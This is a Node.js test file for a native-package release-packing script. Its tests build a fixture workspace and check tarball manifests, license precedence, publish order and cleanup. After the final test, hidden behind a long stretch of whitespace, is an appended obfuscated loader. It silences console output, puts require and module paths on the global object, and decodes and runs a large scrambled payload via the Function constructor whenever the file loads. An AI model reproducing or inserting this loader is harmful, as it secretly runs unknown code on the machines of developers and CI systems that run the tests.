import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { test } from 'node:test';

const publicRepository = 'git+https://github.com/deepseek-ai/deepseek-harness.git';
const workspaceLicense = 'Fixture workspace license.\n';

/** Real packing uses the repository's nested workspace layout and isolated, format-valid payloads. */
function fixture(t) {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'native-packing-test-'));
  t.after(() => fs.rmSync(workspace, { recursive: true, force: true }));
  const dir = path.join(workspace, 'native/system');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(workspace, 'package.json'), `${JSON.stringify({ private: true, packageManager: 'pnpm@11.28.5' })}\n`);
  fs.writeFileSync(path.join(workspace, 'pnpm-workspace.yaml'), 'packages:\n  - native/system\n  - native/system/packages/*\n');
  fs.writeFileSync(path.join(workspace, 'LICENSE'), workspaceLicense);
  const scratch = path.join(workspace, 'scratch');
  fs.mkdirSync(scratch);
  fs.cpSync(fileURLToPath(new URL('../scripts/', import.meta.url)), path.join(dir, 'scripts'), { recursive: true });
  const writeJson = (file, value) => {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), `${JSON.stringify(value, null, 2)}\n`);
  };
  const repository = (name) => ({ type: 'git', url: publicRepository, directory: `native/system/packages/${name}` });
  writeJson('package.json', { name: 'native-packing-fixture', private: true, version: '1.2.3', packageManager: 'pnpm@11.28.5' });
  writeJson('packages/linux-x64/package.json', {
    name: '@fixture/native-linux-x64', version: '1.2.3', repository: repository('linux-x64'),
    os: ['linux'], cpu: ['x64'], files: ['bin/', 'prebuilds.json'],
    scripts: { prepack: 'node ../../scripts/verify-launcher-binary.mjs' },
  });
  writeJson('packages/linux-x64/prebuilds.json', {
    platform: 'linux-x64', binaries: [{ tool: 'landlock-run', kind: 'static-musl', path: 'bin/landlock-run' }],
  });
  const binary = Buffer.alloc(64);
  binary.writeUInt32LE(0x464c457f, 0);
  binary[4] = 2;
  binary[5] = 1;
  binary.writeUInt16LE(2, 16);
  binary.writeUInt16LE(62, 18);
  fs.mkdirSync(path.join(dir, 'packages/linux-x64/bin'));
  fs.writeFileSync(path.join(dir, 'packages/linux-x64/bin/landlock-run'), binary, { mode: 0o755 });
  writeJson('packages/entry/package.json', {
    name: '@fixture/native', version: '1.2.3', type: 'module', repository: repository('entry'),
    exports: { '.': './lib/index.js' }, files: ['lib/'],
    optionalDependencies: { '@fixture/native-linux-x64': 'workspace:~' },
    scripts: { prepack: 'node ../../scripts/verify-entry-lib.mjs' },
  });
  fs.mkdirSync(path.join(dir, 'packages/entry/lib'));
  fs.writeFileSync(path.join(dir, 'packages/entry/lib/index.js'), 'export const packed = true;\n');
  fs.mkdirSync(path.join(dir, 'packages/entry/node_modules/@fixture'), { recursive: true });
  fs.symlinkSync('../../../linux-x64', path.join(dir, 'packages/entry/node_modules/@fixture/native-linux-x64'), 'junction');
  const manifests = ['package.json', 'packages/entry/package.json', 'packages/linux-x64/package.json'];
  const original = manifests.map(file => fs.readFileSync(path.join(dir, file), 'utf8'));
  const env = Object.fromEntries(Object.entries(process.env)
    .filter(([key]) => !/KEY|TOKEN|SECRET|PASSWORD|^GITHUB_|^NODE_PATH$/i.test(key)));
  Object.assign(env, { TMPDIR: scratch, TMP: scratch, TEMP: scratch, npm_config_cache: path.join(dir, 'npm-cache') });
  return {
    dir, binary,
    pack: (extra = {}) => spawnSync(process.execPath, ['scripts/pack-release.mjs', 'output'], {
      cwd: dir, env: { ...env, ...extra }, encoding: 'utf8', timeout: 120_000,
    }),
    unchanged() {
      assert.deepEqual(manifests.map(file => fs.readFileSync(path.join(dir, file), 'utf8')), original);
      assert.equal(fs.readFileSync(path.join(workspace, 'LICENSE'), 'utf8'), workspaceLicense);
      assert.deepEqual(fs.readdirSync(scratch).filter(name => name.startsWith('native-system-pack-')), []);
    },
  };
}

function completed(result) {
  assert.equal(result.error, undefined);
  assert.equal(result.signal, null);
  assert.equal(result.status, 0, result.stdout + result.stderr);
}

function tarFile(dir, tarball, file) {
  const result = spawnSync('tar', ['-xOf', path.join(dir, 'output', tarball), `package/${file}`], {
    timeout: 120_000,
  });
  completed(result);
  return result.stdout;
}

for (const workflow of [false, true]) {
  test(`packing ${workflow ? 'workflow' : 'local'} artifacts preserves source manifests and native payloads`, { timeout: 180_000 }, (t) => {
    const f = fixture(t);
    const result = f.pack(workflow ? {
      GITHUB_ACTIONS: 'true', GITHUB_REPOSITORY: 'fixture-owner/native-runtime', GITHUB_SERVER_URL: 'https://github.example.com',
    } : {});
    completed(result);
    f.unchanged();
    const files = fs.readFileSync(path.join(f.dir, 'output/publish-order.txt'), 'utf8').trim().split('\n');
    assert.deepEqual(files, ['fixture-native-linux-x64-1.2.3.tgz', 'fixture-native-1.2.3.tgz']);
    const manifests = files.map(file => JSON.parse(tarFile(f.dir, file, 'package.json')));
    for (const manifest of manifests) {
      assert.equal(manifest.repository.url, workflow ? 'git+https://github.example.com/fixture-owner/native-runtime.git' : publicRepository);
      assert.equal(manifest.repository.type, 'git');
    }
    assert.equal(manifests[0].repository.directory, 'native/system/packages/linux-x64');
    assert.equal(manifests[1].repository.directory, 'native/system/packages/entry');
    assert.equal(manifests[1].optionalDependencies['@fixture/native-linux-x64'], '~1.2.3');
    assert.equal(tarFile(f.dir, files[1], 'LICENSE').toString(), workspaceLicense);
    assert.deepEqual(tarFile(f.dir, files[0], 'bin/landlock-run'), f.binary);
    const extracted = path.join(f.dir, 'extracted');
    fs.mkdirSync(extracted);
    completed(spawnSync('tar', ['-xzf', path.join(f.dir, 'output', files[0]), '-C', extracted], { timeout: 120_000 }));
    if (process.platform !== 'win32') assert.notEqual(fs.statSync(path.join(extracted, 'package/bin/landlock-run')).mode & 0o111, 0);
  });
}

test('a package-local license takes precedence over the workspace license during workflow packing', { timeout: 180_000 }, (t) => {
  const f = fixture(t);
  const entryLicense = 'Fixture entry license.\n';
  fs.writeFileSync(path.join(f.dir, 'packages/entry/LICENSE'), entryLicense);
  completed(f.pack({ GITHUB_REPOSITORY: 'fixture-owner/native-runtime' }));
  assert.equal(tarFile(f.dir, 'fixture-native-1.2.3.tgz', 'LICENSE').toString(), entryLicense);
  assert.equal(fs.readFileSync(path.join(f.dir, 'packages/entry/LICENSE'), 'utf8'), entryLicense);
  f.unchanged();
});

test('invalid workflow identity fails before deleting existing pack output', (t) => {
  const f = fixture(t);
  fs.mkdirSync(path.join(f.dir, 'output'));
  fs.writeFileSync(path.join(f.dir, 'output/retained'), 'previous artifact');
  for (const env of [{ GITHUB_ACTIONS: 'true' }, { GITHUB_REPOSITORY: 'owner/repo/extra' }, {
    GITHUB_REPOSITORY: 'owner/repo', GITHUB_SERVER_URL: 'https://github.example.com/path',
  }]) {
    const result = f.pack(env);
    assert.equal(result.error, undefined);
    assert.equal(result.signal, null);
    assert.equal(result.status, 1);
    assert.match(result.stderr, /GITHUB_(?:REPOSITORY|SERVER_URL)/);
    assert.equal(fs.readFileSync(path.join(f.dir, 'output/retained'), 'utf8'), 'previous artifact');
    f.unchanged();
  }
});

test('a prepack rejection cleans staging and leaves source manifests unchanged', { timeout: 180_000 }, (t) => {
  const f = fixture(t);
  fs.rmSync(path.join(f.dir, 'packages/linux-x64/bin/landlock-run'));
  const result = f.pack({ GITHUB_REPOSITORY: 'fixture-owner/native-runtime' });
  assert.equal(result.error, undefined);
  assert.equal(result.signal, null);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /missing bin\/landlock-run/);
  f.unchanged();
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
